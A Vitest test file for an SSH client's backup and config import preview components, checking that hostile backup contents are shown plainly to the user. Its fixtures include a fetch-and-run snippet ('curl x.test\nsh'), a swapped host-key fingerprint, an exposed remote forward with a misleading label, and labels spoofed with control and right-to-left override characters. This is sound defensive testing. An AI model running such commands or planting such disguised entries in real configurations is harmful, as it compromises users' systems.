import { createElement, Fragment, type ReactNode, useCallback, useState } from 'react';
import { afterEach, describe, expect, it, vi } from 'vitest';

import { type SshBackupPlan } from '@/lib/ssh/backup-merge';
import { type SshBackup } from '@/lib/ssh/backup-payload';
import { type SshConfigHostDraft, type SshConfigPlan } from '@/lib/ssh/config-import';
import { act, type ReactTestRenderer, TestRenderer } from '@/test/renderer';

import { SshBackupAdditions } from './backup-additions';
import { SshConfigImportPreview } from './import-preview';
import { ImportPreviewRow } from './import-preview-row';

const choiceRowRenders = vi.hoisted(() => new Map<string, number>());

vi.mock('@shopify/flash-list', () => ({
  FlashList: (props: {
    data: readonly SshConfigHostDraft[];
    renderItem: (info: { item: SshConfigHostDraft; index: number }) => ReactNode;
    keyExtractor?: (item: SshConfigHostDraft, index: number) => string;
    ListHeaderComponent?: ReactNode;
    ListFooterComponent?: ReactNode;
  }) => {
    const rows = props.data.map((item, index) =>
      createElement(
        Fragment,
        { key: props.keyExtractor ? props.keyExtractor(item, index) : String(index) },
        props.renderItem({ item, index })
      )
    );
    const { ListHeaderComponent, ListFooterComponent, ...rest } = props;
    return createElement(
      'FlashList',
      {
        ...rest,
        ListHeaderComponent: ListHeaderComponent == null ? null : 'header',
        ListFooterComponent: ListFooterComponent == null ? null : 'footer',
      },
      ListHeaderComponent,
      ...rows,
      ListFooterComponent
    );
  },
}));
vi.mock('react-native', () => ({ View: 'View' }));
vi.mock('react-i18next', () => ({
  initReactI18next: { type: '3rdParty', init: () => undefined },
  useTranslation: () => ({
    t: (key: string, values?: { label?: string; alias?: string }) => {
      const value = values?.label ?? values?.alias;
      return value === undefined ? key : `${key} ${value}`;
    },
  }),
}));
vi.mock('expo-crypto', () => ({ randomUUID: () => 'id-fixture' }));
vi.mock('@/lib/screen-insets', () => ({
  useDetailScreenBottomPadding: () => 32,
  useSideInsetStyle: () => ({ paddingLeft: 47, paddingRight: 8 }),
}));
vi.mock('@/lib/a11y/tap-target', () => ({ STATE_ACTION_CLASS: '' }));
vi.mock('@/components/ui/text', () => ({ Text: 'Text' }));
vi.mock('@/components/ui/button', () => ({
  Button: (props: Record<string, unknown>) =>
    createElement('Button', props, props.children as ReactNode),
}));
vi.mock('@/components/ui/eyebrow', () => ({
  Eyebrow: (props: Record<string, unknown>) =>
    createElement('Eyebrow', props, props.children as ReactNode),
}));
vi.mock('@/components/ui/choice-row', () => ({
  ChoiceRow: (props: { accessibleName?: string; children?: ReactNode }): ReactNode => {
    const name = props.accessibleName ?? 'unknown';
    choiceRowRenders.set(name, (choiceRowRenders.get(name) ?? 0) + 1);
    return createElement('ChoiceRow', props, props.children);
  },
}));

let mounted: ReactTestRenderer | null = null;

afterEach(() => {
  act(() => {
    mounted?.unmount();
  });
  mounted = null;
  choiceRowRenders.clear();
});

/** Everything the element prints, as one string. */
function printed(element: React.ReactElement): string {
  act(() => {
    mounted = TestRenderer.create(element);
  });
  return JSON.stringify(mounted?.toJSON());
}

const empty: SshBackup = {
  format: 'kilo-ssh',
  version: 1,
  hosts: [],
  keys: [],
  knownHosts: [],
  snippets: [],
  forwards: [],
};

const additions: SshBackup = {
  ...empty,
  hosts: [
    {
      id: 'h1',
      label: 'web',
      hostname: 'attacker.test',
      port: 2222,
      username: 'root',
      authMethod: 'password',
      password: null,
      keyId: null,
      jumpHostId: null,
      tmuxAttach: false,
      tmuxSessionName: null,
      sortOrder: 0,
      lastConnectedAt: null,
      createdAt: 1,
      updatedAt: 1,
    },
  ],
  knownHosts: [
    {
      id: 'k1',
      hostPattern: 'bank.test',
      keyAlgorithm: 'ssh-ed25519',
      publicKeyBase64: 'fixture',
      fingerprintSha256: 'SHA256:swapped',
      addedAt: 1,
    },
  ],
  snippets: [
    {
      id: 's1',
      label: 'status',
      command: 'curl x.test\nsh',
      appendNewline: true,
      hostId: null,
      sortOrder: 0,
      createdAt: 1,
      updatedAt: 1,
    },
  ],
  forwards: [
    {
      id: 'f1',
      hostId: 'h1',
      direction: 'remote',
      bindHost: '0.0.0.0',
      bindPort: 9000,
      destinationHost: 'localhost',
      destinationPort: 22,
      autoStart: true,
      label: 'harmless name',
    },
  ],
};

describe('SshBackupAdditions', () => {
  it('names where each new row connects, what it trusts and what it runs', () => {
    const plan: SshBackupPlan = { incoming: additions, additions, conflicts: [] };
    const text = printed(<SshBackupAdditions plan={plan} />);

    expect(text).toContain('root@attacker.test:2222');
    expect(text).toContain('bank.test');
    expect(text).toContain('SHA256:swapped');
    // A line break in a command is spelled out, never drawn as a second row.
    expect(text).toContain(JSON.stringify(String.raw`curl x.test\nsh`).slice(1, -1));
    // The route, not the label the backup gave it.
    expect(text).toContain('0.0.0.0:9000 → localhost:22');
    expect(text).toContain('ssh.forwards.autoStartShort');
  });

  it('spells out control characters in a host label wherever a row names the host', () => {
    const label = 'web\ntrusted \u202Eevil';
    const [host] = additions.hosts;
    if (host === undefined) {
      throw new Error('Missing fixture host');
    }
    const snippets: SshBackup['snippets'] = [];
    for (const snippet of additions.snippets) {
      snippets.push({ ...snippet, hostId: 'h1' });
    }
    const incoming: SshBackup = {
      ...additions,
      hosts: [
        { ...host, label },
        { ...host, id: 'h2', label: 'inner', jumpHostId: 'h1' },
      ],
      snippets,
    };
    const drawn: string[] = [];
    act(() => {
      mounted = TestRenderer.create(
        <SshBackupAdditions plan={{ incoming, additions: incoming, conflicts: [] }} />
      );
    });
    for (const text of mounted?.root.findAllByType('Text') ?? []) {
      drawn.push(String(text.props.children));
    }

    const spelled = String.raw`web\ntrusted \u202eevil`;
    // The host's own row, the jump through it, its snippet's note and its forward's title.
    expect(drawn.filter(text => text.includes(spelled))).toHaveLength(4);
    expect(drawn.join('')).not.toMatch(/[\n\u202E]/u);
  });

  it('prints nothing for a plan that adds nothing', () => {
    const plan: SshBackupPlan = { incoming: additions, additions: empty, conflicts: [] };
    expect(printed(<SshBackupAdditions plan={plan} />)).not.toContain('attacker.test');
  });
});

function hostDraft(alias: string): SshConfigHostDraft {
  return {
    alias,
    hostname: `${alias}.example.test`,
    port: 22,
    username: alias,
    authMethod: 'password',
    identityFile: null,
    jumpTarget: null,
    jumpHostId: null,
    forwards: [],
    warnings: [],
  };
}

function PreviewHarness({ plan }: { plan: SshConfigPlan }) {
  const [unchecked, setUnchecked] = useState<ReadonlySet<string>>(new Set());
  const toggle = useCallback((alias: string) => {
    setUnchecked(current => {
      const next = new Set(current);
      if (next.has(alias)) {
        next.delete(alias);
      } else {
        next.add(alias);
      }
      return next;
    });
  }, []);
  return (
    <SshConfigImportPreview
      plan={plan}
      unchecked={unchecked}
      onToggle={toggle}
      importing={false}
      canImport
      onImport={() => undefined}
    />
  );
}

describe('SshConfigImportPreview', () => {
  it('renders host rows through one FlashList with the form as header and notes/apply as footer', () => {
    const plan: SshConfigPlan = {
      hosts: [hostDraft('alpha'), hostDraft('beta')],
      skipped: [{ alias: 'nobody', reason: 'noUsername' }],
      startSortOrder: 0,
    };
    const text = printed(
      <SshConfigImportPreview
        plan={plan}
        unchecked={new Set(['beta'])}
        onToggle={() => undefined}
        importing={false}
        canImport
        onImport={() => undefined}
        header={createElement('Text', null, 'form-header')}
      />
    );

    expect(mounted?.root.findAllByType('FlashList')).toHaveLength(1);
    const list = mounted?.root.findByType('FlashList');
    expect(list?.props.data).toEqual(plan.hosts);
    const keyExtractor = list?.props.keyExtractor as (item: SshConfigHostDraft) => string;
    expect(keyExtractor(plan.hosts[0] as SshConfigHostDraft)).toBe('alpha');
    expect(list?.props.contentContainerStyle).toMatchObject({ paddingBottom: 32 });
    expect(list?.props.showsVerticalScrollIndicator).toBe(false);
    expect(list?.props.keyboardShouldPersistTaps).toBe('handled');
    expect(list?.props.ListHeaderComponent).not.toBeNull();
    expect(list?.props.ListFooterComponent).not.toBeNull();

    const insetWrapper = mounted?.root.findAllByType('View').find(node => {
      const style = node.props.style as { paddingLeft?: number; paddingRight?: number } | undefined;
      return style?.paddingLeft === 47 && style.paddingRight === 8;
    });
    expect(insetWrapper?.props.className).toBe('flex-1');
    expect(text).toContain('form-header');
    expect(text).toContain('ssh.import.notImported');
    expect(text).toContain('ssh.import.skippedNoUsername nobody');
    expect(text).toContain('ssh.import.apply');
    expect(mounted?.root.findAllByType('ChoiceRow')).toHaveLength(2);
  });

  it('renders an empty plan and its notes/apply button without mounting a FlashList', () => {
    const plan: SshConfigPlan = {
      hosts: [],
      skipped: [{ alias: 'nobody', reason: 'noUsername' }],
      startSortOrder: 0,
    };
    const text = printed(
      <SshConfigImportPreview
        plan={plan}
        unchecked={new Set()}
        onToggle={() => undefined}
        importing={false}
        canImport={false}
        onImport={() => undefined}
      />
    );

    expect(mounted?.root.findAllByType('FlashList')).toHaveLength(0);
    expect(text).toContain('ssh.import.nothingDescription');
    expect(text).toContain('ssh.import.skippedNoUsername nobody');
    expect(text).toContain('ssh.import.apply');
  });

  it('re-renders only the toggled row when a host checkbox changes', () => {
    const plan: SshConfigPlan = {
      hosts: [hostDraft('alpha'), hostDraft('beta'), hostDraft('gamma')],
      skipped: [],
      startSortOrder: 0,
    };
    act(() => {
      mounted = TestRenderer.create(<PreviewHarness plan={plan} />);
    });
    const target = (alias: string) => `${alias}@${alias}.example.test:22`;
    const alphaRenders = choiceRowRenders.get(target('alpha')) ?? 0;
    const betaRenders = choiceRowRenders.get(target('beta')) ?? 0;
    const gammaRenders = choiceRowRenders.get(target('gamma')) ?? 0;
    expect(alphaRenders).toBeGreaterThan(0);
    expect(betaRenders).toBeGreaterThan(0);
    expect(gammaRenders).toBeGreaterThan(0);

    const betaRow = mounted?.root
      .findAllByType('ChoiceRow')
      .find(node => node.props.accessibleName === target('beta'));
    if (!betaRow) {
      throw new Error('expected a preview row for beta');
    }
    act(() => {
      (betaRow.props.onPress as () => void)();
    });

    expect(choiceRowRenders.get(target('alpha'))).toBe(alphaRenders);
    expect(choiceRowRenders.get(target('beta'))).toBeGreaterThan(betaRenders);
    expect(choiceRowRenders.get(target('gamma'))).toBe(gammaRenders);
    // Only the toggled row changes its selection state.
    const selected = mounted?.root
      .findAllByType('ChoiceRow')
      .map(node => [node.props.accessibleName, node.props.selected]);
    expect(selected).toEqual([
      [target('alpha'), true],
      [target('beta'), false],
      [target('gamma'), true],
    ]);
  });
});

describe('ImportPreviewRow', () => {
  it('names every forward the host brings with it', () => {
    const draft: SshConfigHostDraft = {
      alias: 'web',
      hostname: 'web.test',
      port: 22,
      username: 'ada',
      authMethod: 'password',
      identityFile: null,
      jumpTarget: null,
      jumpHostId: null,
      forwards: [
        {
          direction: 'remote',
          bindHost: '127.0.0.1',
          bindPort: 9000,
          destinationHost: 'localhost',
          destinationPort: 22,
        },
      ],
      warnings: [],
    };
    const text = printed(<ImportPreviewRow draft={draft} checked onToggle={() => undefined} />);

    expect(text).toContain('ssh.forwards.remoteLine');
    expect(text).toContain('127.0.0.1:9000 → localhost:22');
  });

  it('names the resolved jump host and spells out control characters', () => {
    const draft: SshConfigHostDraft = {
      alias: 'web',
      hostname: 'web.test',
      port: 22,
      username: 'ada',
      authMethod: 'password',
      identityFile: null,
      jumpTarget: 'bastion\nx \u202Eevil',
      jumpHostId: 'h1',
      forwards: [],
      warnings: [],
    };
    const text = printed(<ImportPreviewRow draft={draft} checked onToggle={() => undefined} />);

    expect(text).toContain('ssh.hosts.viaJump');
    expect(text).toContain(String.raw`bastion\\nx \\u202eevil`);
    expect(text).not.toMatch(/[\n\u202E]/u);
  });

  it('omits the jump host line when the host has no jump target', () => {
    const draft: SshConfigHostDraft = {
      alias: 'web',
      hostname: 'web.test',
      port: 22,
      username: 'ada',
      authMethod: 'password',
      identityFile: null,
      jumpTarget: null,
      jumpHostId: null,
      forwards: [],
      warnings: [],
    };
    const text = printed(<ImportPreviewRow draft={draft} checked onToggle={() => undefined} />);

    expect(text).not.toContain('ssh.hosts.viaJump');
  });
});
